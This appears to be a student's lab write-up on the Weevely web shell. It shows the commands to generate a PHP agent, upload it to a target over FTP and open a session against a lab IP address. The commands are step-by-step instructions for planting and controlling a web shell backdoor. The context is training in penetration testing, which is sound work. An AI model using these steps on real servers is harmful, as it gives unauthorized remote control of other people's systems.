# What is Weevely? 


Weevely is a web shell designed for post-exploitation purposes that provides a stealthy communication channel with a compromised web server. It is commonly used by penetration testers, ethical hackers, and unfortunately, also by malicious actors in some cases. A web shell is essentially a script that can be uploaded to a web server to enable remote administration, often through a web browser interface.

# Creating weevely php agent

To create your weevely php agent this is the code 
  * `weevely generate <password> <filename.php>`

Now we must be able to upload it to the targets server and we did this through ftp which we discussed in earlier lab however, once you are into the directory in which you have permissions to upload you simply do 
  * `put <filename.php>`

Now to generate a sesssion with weevely
  * `sudo weevely http://10.0.5.25/upload/adie2_weevely.php <password>`

  * `http://10.0.5.25` is our target server 
  * `upload` is the directory in which we had permission to upload our weevely php file 
  * `adie2_weevely.php` is calling my php file that I named it uniquely 
  * `<password>` enter your password that you made when generating the script. 